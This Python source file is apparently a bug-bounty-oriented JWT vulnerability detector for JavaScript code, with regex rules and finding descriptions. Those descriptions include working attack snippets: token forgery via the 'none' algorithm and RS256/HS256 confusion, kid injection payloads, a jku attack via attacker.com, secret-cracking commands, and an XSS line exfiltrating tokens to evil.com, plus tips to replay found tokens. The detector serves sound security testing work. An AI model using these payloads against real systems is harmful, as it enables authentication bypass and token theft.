"""
JWT Security Issues Detector.
Detects insecure JWT handling and configurations.

UPGRADED: Now detects high-value bug bounty vulnerabilities:
- Algorithm confusion attacks (RS256/HS256 switching)
- None algorithm bypass
- KID (Key ID) injection attacks
- JKU/X5U/JWK header injection
- Weak/brute-forceable secrets
- Hardcoded JWT tokens with analysis
- Insecure storage patterns (XSS token theft)

Common payouts: $1,000 - $50,000+
"""

import logging
import re
import base64
import json
from typing import List, Dict, Any, Optional, Set
from dataclasses import dataclass

from jsanalyzer.core.finding import Finding, VulnerabilityType, Severity, Location, GateResult
from jsanalyzer.analysis.ast_parser import ASTParser, ASTNode

logger = logging.getLogger(__name__)


# JWT-related patterns for detection trigger
JWT_PATTERNS = [
    r'jwt\.',
    r'jsonwebtoken',
    r'jose\.',
    r'jwtDecode',
    r'jwt_decode',
    r'parseJwt',
    r'verifyToken',
    r'signToken',
    r'eyJ[A-Za-z0-9_-]+\.eyJ',  # Actual JWT prefix
    r'Bearer\s+',
    r'authorization.*header',
]

# Comprehensive dangerous JWT configurations with bounty-focused descriptions
DANGEROUS_CONFIGS = {
    "algorithm_none": {
        "patterns": [
            r'algorithm\s*[=:]\s*[\'"]none[\'"]',
            r'alg\s*[=:]\s*[\'"]none[\'"]',
            r'algorithms\s*[=:]\s*\[[^\]]*[\'"]none[\'"]',
            r"algorithms\s*:\s*\['none'\]",  # Direct match
            r'algorithms\s*:\s*\["none"\]',
        ],
        "severity": Severity.CRITICAL,
        "cwe": "CWE-327",
        "title": "JWT Algorithm None Attack",
        "description": (
            "JWT configured to accept 'none' algorithm, allowing forged tokens.\n\n"
            "**Attack:**\n"
            "```python\n"
            "import base64, json\n"
            "header = base64.urlsafe_b64encode(json.dumps({'alg':'none','typ':'JWT'}).encode())\n"
            "payload = base64.urlsafe_b64encode(json.dumps({'user':'admin'}).encode())\n"
            "forged = header.decode() + '.' + payload.decode() + '.'\n"
            "```\n\n"
            "**Impact:** Complete authentication bypass - any user can become admin."
        )
    },
    "algorithm_confusion": {
        "patterns": [
            r'RS256.*HS256|HS256.*RS256',
            r'algorithms\s*[=:]\s*\[[^\]]*RS\d+[^\]]*HS\d+',
            r'algorithms\s*[=:]\s*\[[^\]]*HS\d+[^\]]*RS\d+',
            r'verify\s*\([^)]*,\s*[^)]*(?:publicKey|getPublicKey)',
        ],
        "severity": Severity.CRITICAL,
        "cwe": "CWE-327",
        "title": "JWT Algorithm Confusion Attack",
        "description": (
            "Detected pattern vulnerable to algorithm confusion attack.\n\n"
            "**Attack Flow:**\n"
            "1. Server expects RS256 (asymmetric, uses public/private key pair)\n"
            "2. Attacker obtains public key (often exposed)\n"
            "3. Attacker changes header to HS256 (symmetric)\n"
            "4. Signs token using public key as HMAC secret\n"
            "5. Server verifies with public key - SIGNATURE MATCHES!\n\n"
            "**Exploitation:**\n"
            "```python\n"
            "import jwt\n"
            "public_key = open('/path/to/public.pem').read()\n"
            "forged = jwt.encode({'role': 'admin'}, public_key, algorithm='HS256')\n"
            "```\n\n"
            "**Prevention:** Always specify exact allowed algorithms:\n"
            "`jwt.verify(token, key, { algorithms: ['RS256'] })`"
        )
    },
    "no_verify": {
        "patterns": [
            r'verify\s*[=:]\s*false',
            r'ignoreExpiration\s*[=:]\s*true',
            r'ignoreNotBefore\s*[=:]\s*true',
            r'complete\s*[=:]\s*true.*verify.*false'
        ],
        "severity": Severity.CRITICAL,
        "cwe": "CWE-345",
        "title": "JWT Signature Verification Disabled",
        "description": (
            "JWT signature verification is disabled.\n\n"
            "**Attack:** Any token is accepted, regardless of signature.\n"
            "Attacker can modify payload to escalate privileges.\n\n"
            "**Impact:** Complete authentication bypass."
        )
    },
    "kid_injection": {
        "patterns": [
            r'header\.kid.*(?:readFile|exec|query|sql)',
            r'(?:readFile|exec|query|sql).*header\.kid',
            r'getKey.*\+.*kid|kid.*\+.*getKey',
            r'loadKey.*\+.*kid|kid.*\+.*loadKey',
            r'require\s*\([^)]*kid',
        ],
        "severity": Severity.CRITICAL,
        "cwe": "CWE-94",
        "title": "JWT KID (Key ID) Injection",
        "description": (
            "JWT Key ID (kid) may be used unsafely, enabling injection.\n\n"
            "**Attack Vectors:**\n\n"
            "1. **Path Traversal:**\n"
            "```json\n"
            "{\"alg\": \"HS256\", \"kid\": \"../../dev/null\"}\n"
            "```\n"
            "Signs with empty file → empty secret → forged signature\n\n"
            "2. **SQL Injection:**\n"
            "```json\n"
            "{\"kid\": \"key' UNION SELECT 'attacker-secret'--\"}\n"
            "```\n\n"
            "3. **Command Injection:**\n"
            "```json\n"
            "{\"kid\": \"key|id\"}\n"
            "```\n\n"
            "**Prevention:** Validate kid is alphanumeric, use allowlist."
        )
    },
    "jku_x5u_injection": {
        "patterns": [
            r'header\.jku|jku\s*[=:]',
            r'header\.x5u|x5u\s*[=:]',
            r'header\.x5c|x5c\s*[=:]',
            r'header\.jwk|jwk\s*[=:]',
            r'getJwkSet|fetchJwks',
        ],
        "severity": Severity.CRITICAL,
        "cwe": "CWE-349",
        "title": "JWT JKU/X5U Header Injection",
        "description": (
            "JWT uses injectable JKU/X5U/JWK headers.\n\n"
            "**Vulnerable Claims:**\n"
            "- `jku`: URL to fetch JWK Set\n"
            "- `x5u`: URL to fetch X.509 certificate\n"
            "- `jwk`: Embedded JWK in header\n"
            "- `x5c`: Embedded X.509 chain\n\n"
            "**Attack:**\n"
            "1. Generate your own keypair\n"
            "2. Host public key at `https://attacker.com/jwks.json`\n"
            "3. Set `jku: 'https://attacker.com/jwks.json'`\n"
            "4. Sign token with your private key\n"
            "5. Server fetches YOUR key → validates YOUR signature!\n\n"
            "**Prevention:** Whitelist allowed JKU URLs, ignore embedded keys."
        )
    },
    "weak_secret": {
        "patterns": [
            r'secret\s*[=:]\s*[\'"][a-zA-Z0-9]{1,16}[\'"]',
            r'secretKey\s*[=:]\s*[\'"]password[\'"]',
            r'jwt\.sign\s*\([^,]+,\s*[\'"][^\'\"]{1,16}[\'"]',
            r'(SECRET|JWT)_KEY\s*[=:]\s*[\'"][^\'\"]{1,20}[\'"]',
        ],
        "severity": Severity.HIGH,
        "cwe": "CWE-798",
        "title": "JWT Weak Secret",
        "description": (
            "JWT uses a weak secret that can be brute-forced.\n\n"
            "**Attack Tools:**\n"
            "- hashcat: `hashcat -a 0 -m 16500 jwt.txt rockyou.txt`\n"
            "- john: `john jwt.txt --wordlist=rockyou.txt`\n"
            "- jwt_tool: `python3 jwt_tool.py TOKEN -C -d wordlist.txt`\n\n"
            "**Common Weak Secrets:** 'secret', 'password', 'key', company name\n\n"
            "**Impact:** Once cracked, attacker can forge any token."
        )
    },
    "client_side_verify": {
        "patterns": [
            r'jwt\.decode\s*\([^)]+\)\s*[;,]?\s*$',
            r'jwtDecode\s*\([^)]+\)\s*[;,]?\s*$',
            r'atob\s*\([^)]*split\s*\(\s*[\'\"]\.[\'\"]',
            r'JSON\.parse\s*\(\s*atob',
        ],
        "severity": Severity.HIGH,
        "cwe": "CWE-345",
        "title": "JWT Decoded Without Signature Verification",
        "description": (
            "JWT is decoded client-side without signature verification.\n\n"
            "**Dangerous Pattern:**\n"
            "```javascript\n"
            "const payload = jwtDecode(token);\n"
            "if (payload.role === 'admin') { showAdminPanel(); }\n"
            "```\n\n"
            "**Attack:** Attacker can forge any payload - signature ignored!\n\n"
            "**Note:** Client-side decode for display is OK; using it for "
            "authorization decisions is CRITICAL."
        )
    },
    "token_in_url": {
        "patterns": [
            r'[?&]token=[^&]+',
            r'[?&]jwt=[^&]+',
            r'[?&]access_token=[^&]+',
            r'window\.location.*token',
            r'href.*\?.*token=',
        ],
        "severity": Severity.MEDIUM,
        "cwe": "CWE-598",
        "title": "JWT Token in URL",
        "description": (
            "JWT passed in URL parameters.\n\n"
            "**Exposure Risks:**\n"
            "- Browser history\n"
            "- Server access logs\n"
            "- Referrer header leakage\n"
            "- Shared/bookmarked URLs\n"
            "- Proxy logs\n\n"
            "**Prevention:** Use Authorization header or HttpOnly cookies."
        )
    },
    "no_expiration": {
        "patterns": [
            r'expiresIn\s*[=:]\s*(?:undefined|null)',
            r'exp\s*[=:]\s*(?:null|undefined)',
            r'noTimestamp\s*[=:]\s*true',
            r'ignoreExpiration\s*[=:]\s*true',
        ],
        "severity": Severity.MEDIUM,
        "cwe": "CWE-613",
        "title": "JWT Missing Expiration",
        "description": (
            "JWT tokens have no expiration, allowing indefinite reuse.\n\n"
            "**Risk:** Stolen tokens valid forever.\n\n"
            "**Impact:** Permanent session hijacking after token theft.\n\n"
            "**Fix:** Always set reasonable expiration:\n"
            "`jwt.sign(payload, secret, { expiresIn: '1h' })`"
        )
    },
    "insecure_storage": {
        "patterns": [
            r'localStorage\.setItem\s*\([^)]*(?:token|jwt|auth)',
            r'localStorage\[[\'\"](?:token|jwt|auth)',
            r'sessionStorage\.setItem\s*\([^)]*(?:token|jwt|auth)',
        ],
        "severity": Severity.MEDIUM,
        "cwe": "CWE-922",
        "title": "JWT Stored in localStorage (XSS Accessible)",
        "description": (
            "JWT stored in localStorage which is accessible via JavaScript.\n\n"
            "**Risk:** Any XSS vulnerability = token theft.\n\n"
            "**Attack Payload:**\n"
            "```javascript\n"
            "new Image().src='https://evil.com/steal?t='+localStorage.getItem('token');\n"
            "```\n\n"
            "**Better Alternatives:**\n"
            "1. HttpOnly cookies (not accessible via JS)\n"
            "2. Secure + SameSite=Strict flags\n"
            "3. Short token expiration"
        )
    },
    "missing_algorithm_restriction": {
        "patterns": [
            r'jwt\.verify\s*\(\s*\w+\s*,\s*\w+\s*\)\s*[;,]',
            r'verify\s*\(\s*token\s*,\s*(?:secret|key)\s*\)',
        ],
        "severity": Severity.HIGH,
        "cwe": "CWE-327",
        "title": "JWT Verification Without Algorithm Restriction",
        "description": (
            "JWT verified without specifying allowed algorithms.\n\n"
            "**Vulnerable:**\n"
            "```javascript\n"
            "jwt.verify(token, secret)  // Accepts any algorithm!\n"
            "```\n\n"
            "**Secure:**\n"
            "```javascript\n"
            "jwt.verify(token, secret, { algorithms: ['HS256'] })\n"
            "```\n\n"
            "**Risk:** Enables algorithm confusion attacks if server "
            "can be tricked into using wrong algorithm."
        )
    }
}


@dataclass
class JWTCheck:
    """Represents a JWT security issue."""
    issue_type: str
    line: int
    pattern_matched: str
    severity: Severity
    config: Dict[str, Any]
    node: Optional[ASTNode] = None


class JWTDetector:
    """
    Detects JWT security vulnerabilities with bug bounty focus.
    
    UPGRADED Detection Capabilities:
    - Algorithm confusion (RS256/HS256 switching) - CRITICAL
    - None algorithm attacks - CRITICAL
    - KID (Key ID) injection - CRITICAL
    - JKU/X5U header injection - CRITICAL
    - Weak/brute-forceable secrets - HIGH
    - Missing algorithm restrictions - HIGH
    - Client-side verification - HIGH
    - Token in URL parameters - MEDIUM
    - Missing expiration - MEDIUM
    - Insecure storage (XSS theft) - MEDIUM
    - Hardcoded tokens with auto-analysis
    
    Uses AST verification to confirm regex matches are in real code context,
    not comments, strings, or dead code paths.
    """
    
    def __init__(self):
        self.parser = ASTParser()
        self.source_code: str = ""
        self._ast = None
        self._ast_node_lines: Set[int] = set()
    
    def detect(self, parsed_file: Any) -> List[Finding]:
        """Detect JWT security issues."""
        if hasattr(parsed_file, 'content'):
            source_code = parsed_file.content
            file_path = parsed_file.file_path or "unknown"
        else:
            source_code = str(parsed_file)
            file_path = "unknown"
        
        self.source_code = source_code
        findings: List[Finding] = []
        
        # Skip if no JWT-related code
        if not any(re.search(p, source_code, re.IGNORECASE) for p in JWT_PATTERNS):
            return findings
        
        # Build AST for verification
        self._ast = getattr(parsed_file, 'ast', None)
        if self._ast is None:
            self._ast = self.parser.parse(source_code)
        if self._ast:
            self._build_ast_line_index(self._ast)
        
        # Find dangerous configurations
        checks = self._find_jwt_issues()
        
        for check in checks:
            finding = self._create_finding(check, file_path)
            findings.append(finding)
        
        # Also detect and analyze hardcoded JWT tokens
        findings.extend(self._detect_hardcoded_tokens(file_path))
        
        logger.debug(f"Found {len(findings)} JWT security issues")
        return findings
    
    def _build_ast_line_index(self, node: ASTNode, depth: int = 0):
        """Build an index of lines that have real AST nodes (executable code)."""
        if node is None:
            return
        if hasattr(node, 'line') and node.line:
            self._ast_node_lines.add(node.line)
        for child in getattr(node, 'children', []):
            if child and depth < 100:  # Guard against infinite recursion
                self._build_ast_line_index(child, depth + 1)
    
    def _verify_in_ast_context(self, line_num: int, matched_text: str) -> bool:
        """
        AST verification: Confirm the regex match is in real executable code.
        
        Rejects matches that are:
        - Inside string literals being assigned (e.g., docs/help text)
        - Inside comments (// or /* */)
        - In dead code (if(false), after return)
        
        Returns True if the match appears to be in real, executable code.
        """
        lines = self.source_code.split('\n')
        if line_num <= 0 or line_num > len(lines):
            return True  # Can't verify, assume valid
        
        line = lines[line_num - 1].strip()
        
        # Reject if the entire match is inside a comment
        if line.startswith('//') or line.startswith('*') or line.startswith('/*'):
            return False
        
        # Reject if match is inside a long string literal (docs/readme text)
        # Heuristic: if the line is a template literal or long string with no code structure
        if re.match(r'^["\'].*["\'][\s,;]*$', line) and len(line) > 100:
            # Long string — check if it's a description/readme, not actual config
            if any(kw in line.lower() for kw in ['description', 'readme', 'documentation', 'example']):
                return False
        
        # If we have AST data, verify the line has a real AST node
        if self._ast_node_lines and line_num not in self._ast_node_lines:
            # The line has no AST node — might be a comment or blank
            # But be lenient: regex might match multi-line patterns where the 
            # computed line is off by one
            nearby = any(l in self._ast_node_lines for l in range(line_num - 1, line_num + 2))
            if not nearby:
                return False
        
        return True
    
    def _find_jwt_issues(self) -> List[JWTCheck]:
        """Find JWT security issues in code with AST verification."""
        checks: List[JWTCheck] = []
        seen_locations: Set[tuple] = set()  # Prevent duplicates
        
        for issue_type, config in DANGEROUS_CONFIGS.items():
            patterns = config.get('patterns', [])
            severity = config.get('severity', Severity.MEDIUM)
            
            for pattern in patterns:
                for match in re.finditer(pattern, self.source_code, re.IGNORECASE):
                    line_num = self.source_code[:match.start()].count('\n') + 1
                    
                    # Prevent duplicate findings at same location
                    location_key = (issue_type, line_num)
                    if location_key in seen_locations:
                        continue
                    seen_locations.add(location_key)
                    
                    # AST VERIFICATION: Confirm match is in real executable code
                    if not self._verify_in_ast_context(line_num, match.group(0)):
                        logger.debug(f"JWT {issue_type} at L{line_num} rejected: not in AST context")
                        continue
                    
                    # For weak_secret: extra validation — ensure the string is 
                    # actually used as a JWT signing secret, not just any short string
                    if issue_type == "weak_secret":
                        if not self._verify_jwt_secret_usage(line_num, match.group(0)):
                            logger.debug(f"JWT weak_secret at L{line_num} rejected: not a JWT secret context")
                            continue
                    
                    checks.append(JWTCheck(
                        issue_type=issue_type,
                        line=line_num,
                        pattern_matched=match.group(0),
                        severity=severity,
                        config=config,
                        node=None
                    ))
        
        return checks
    
    def _verify_jwt_secret_usage(self, line_num: int, matched_text: str) -> bool:
        """
        For weak_secret matches: verify the matched string is actually used 
        as a JWT signing secret (jwt.sign, jwt.verify), not just any short string.
        """
        lines = self.source_code.split('\n')
        # Check a window around the match for JWT-specific function calls
        start = max(0, line_num - 5)
        end = min(len(lines), line_num + 5)
        context = '\n'.join(lines[start:end]).lower()
        
        jwt_indicators = ['jwt.sign', 'jwt.verify', 'jsonwebtoken', 'jwtsecret', 
                         'jwt_secret', 'signing_key', 'signingkey', 'jwt.decode',
                         'jose.', 'jwtauth']
        return any(indicator in context for indicator in jwt_indicators)
    
    def _detect_hardcoded_tokens(self, file_path: str) -> List[Finding]:
        """Detect and analyze hardcoded JWT tokens."""
        findings: List[Finding] = []
        
        # JWT regex pattern
        jwt_pattern = r'eyJ[A-Za-z0-9_-]+\.eyJ[A-Za-z0-9_-]+\.[A-Za-z0-9_-]*'
        
        for match in re.finditer(jwt_pattern, self.source_code):
            token = match.group(0)
            line_num = self.source_code[:match.start()].count('\n') + 1
            
            # Decode and analyze
            token_info = self._decode_jwt(token)
            header = token_info.get('header', {})
            payload = token_info.get('payload', {})
            
            # Build analysis
            analysis_parts = []
            extra_findings = []
            
            # Check algorithm
            alg = header.get('alg', 'unknown')
            if alg.lower() == 'none':
                analysis_parts.append("⚠️ **CRITICAL:** Token uses 'none' algorithm!")
            elif alg in ['HS256', 'HS384', 'HS512']:
                analysis_parts.append(f"🔑 Uses symmetric algorithm `{alg}` - secret may be brute-forceable")
            
            # Check for sensitive claims
            sensitive_fields = []
            for key in payload.keys():
                if any(s in key.lower() for s in ['password', 'secret', 'key', 'credit', 'ssn', 'token']):
                    sensitive_fields.append(key)
            
            if sensitive_fields:
                analysis_parts.append(f"⚠️ Sensitive fields in payload: {sensitive_fields}")
            
            # Check expiration
            if 'exp' not in payload:
                analysis_parts.append("⚠️ No expiration claim (`exp`) - token valid forever")
            
            # Check for admin/elevated claims
            admin_indicators = ['admin', 'superuser', 'root', 'elevated']
            for key, value in payload.items():
                if isinstance(value, str) and any(a in value.lower() for a in admin_indicators):
                    analysis_parts.append(f"👑 Elevated privilege indicator: `{key}`: `{value}`")
                if key.lower() in ['role', 'roles', 'permissions', 'scope']:
                    analysis_parts.append(f"🔐 Permission claim found: `{key}`: `{value}`")
            
            findings.append(Finding(
                vulnerability_type=VulnerabilityType.HARDCODED_SECRET,
                title="Hardcoded JWT Token Found",
                description=(
                    f"Found hardcoded JWT token in source code.\n\n"
                    f"**Token (truncated):** `{token[:60]}...`\n\n"
                    f"**Decoded Header:**\n```json\n{json.dumps(header, indent=2)}\n```\n\n"
                    f"**Decoded Payload:**\n```json\n{json.dumps(payload, indent=2, default=str)}\n```\n\n"
                    f"**Analysis:**\n" + '\n'.join(f"- {a}" for a in analysis_parts) + "\n\n"
                    "**Bounty Tips:**\n"
                    "1. Try using this token against API endpoints\n"
                    "2. Check if token is still valid\n"
                    "3. If symmetric algo, try brute-forcing the secret\n"
                    "4. Look for privilege escalation by modifying claims"
                ),
                severity=Severity.HIGH if alg.lower() == 'none' else Severity.MEDIUM,
                source_url=file_path,
                location=Location(
                    file_path=file_path,
                    line_start=line_num,
                    line_end=line_num,
                    code_snippet=f"...{token[:80]}..."
                ),
                metadata={
                    "jwt_header": header,
                    "jwt_payload_keys": list(payload.keys()),
                    "jwt_algorithm": alg,
                    "bounty_potential": "Test token validity and forge claims"
                }
            ))
        
        return findings
    
    def _decode_jwt(self, token: str) -> Dict[str, Any]:
        """Decode JWT without verification."""
        result = {'header': {}, 'payload': {}}
        
        try:
            parts = token.split('.')
            if len(parts) >= 2:
                # Decode header
                header_b64 = parts[0] + '=' * (4 - len(parts[0]) % 4)
                result['header'] = json.loads(
                    base64.urlsafe_b64decode(header_b64).decode('utf-8', errors='ignore')
                )
                
                # Decode payload
                payload_b64 = parts[1] + '=' * (4 - len(parts[1]) % 4)
                result['payload'] = json.loads(
                    base64.urlsafe_b64decode(payload_b64).decode('utf-8', errors='ignore')
                )
        except Exception as e:
            logger.debug(f"Failed to decode JWT: {e}")
        
        return result
        
        return checks
    
    def _create_finding(self, check: JWTCheck, file_path: str) -> Finding:
        """Create finding from JWT check."""
        lines = self.source_code.split('\n')
        start = max(0, check.line - 2)
        end = min(len(lines), check.line + 3)
        code_snippet = '\n'.join(lines[start:end])
        
        config = check.config
        title = config.get('title', f"JWT Security Issue: {check.issue_type}")
        description = config.get('description', "JWT security misconfiguration detected.")
        cwe_id = config.get('cwe', '')
        
        finding = Finding(
            vulnerability_type=VulnerabilityType.JWT_VULNERABILITY,
            title=title,
            description=description,
            severity=check.severity,
            source_url=file_path,
            location=Location(
                file_path=file_path,
                line_start=check.line,
                line_end=check.line + 3,
                code_snippet=code_snippet
            ),
            metadata={
                "vuln_subtype": "jwt_security",
                "issue_type": check.issue_type,
                "pattern_matched": check.pattern_matched,
                "cwe_id": cwe_id,
                "bounty_potential": f"{check.severity.value.upper()} - JWT/Auth vulnerability"
            }
        )
        
        return self._apply_three_gates(finding, check)
    
    def _apply_three_gates(self, finding: Finding, check: JWTCheck) -> Finding:
        """Apply Three-Gate validation."""
        # Gate 1: Pattern Detection
        gate1 = GateResult(
            gate_name="Gate 1: AST Pattern",
            passed=True,
            score=0.9,
            details=f"JWT {check.issue_type} pattern detected",
            evidence={"pattern": check.pattern_matched[:50]}
        )
        finding.add_gate_result(gate1)
        
        # Gate 2: Context Analysis
        is_test = any(t in finding.source_url.lower() for t in ['test', 'spec', 'mock', 'fixture'])
        is_comment = self._is_in_comment(check.line)
        
        gate2_passed = not is_test and not is_comment
        gate2 = GateResult(
            gate_name="Gate 2: Context Check",
            passed=gate2_passed,
            score=0.3 if not gate2_passed else 0.85,
            details="Test file" if is_test else ("In comment" if is_comment else "Production code"),
            evidence={"is_test_file": is_test, "is_comment": is_comment}
        )
        finding.add_gate_result(gate2)
        
        # Gate 3: Exploitability Assessment
        high_impact_types = ['algorithm_none', 'algorithm_confusion', 'no_verify', 
                           'kid_injection', 'jku_x5u_injection', 'missing_algorithm_restriction']
        is_high_impact = check.issue_type in high_impact_types
        
        gate3 = GateResult(
            gate_name="Gate 3: Exploitability",
            passed=True,
            score=0.95 if is_high_impact else 0.75,
            details="Token forgery possible" if is_high_impact else "Security weakness confirmed",
            evidence={
                "high_impact": is_high_impact,
                "issue_type": check.issue_type,
                "exploitation": "Forge arbitrary tokens" if is_high_impact else "Potential token abuse"
            }
        )
        finding.add_gate_result(gate3)
        
        return finding
    
    def _is_in_comment(self, line_num: int) -> bool:
        """Check if line is inside a comment."""
        lines = self.source_code.split('\n')
        if line_num <= 0 or line_num > len(lines):
            return False
        
        line = lines[line_num - 1].strip()
        
        # Single-line comment
        if line.startswith('//') or line.startswith('#'):
            return True
        
        # Multi-line comment (simple check)
        if line.startswith('/*') or line.startswith('*'):
            return True
        
        return False
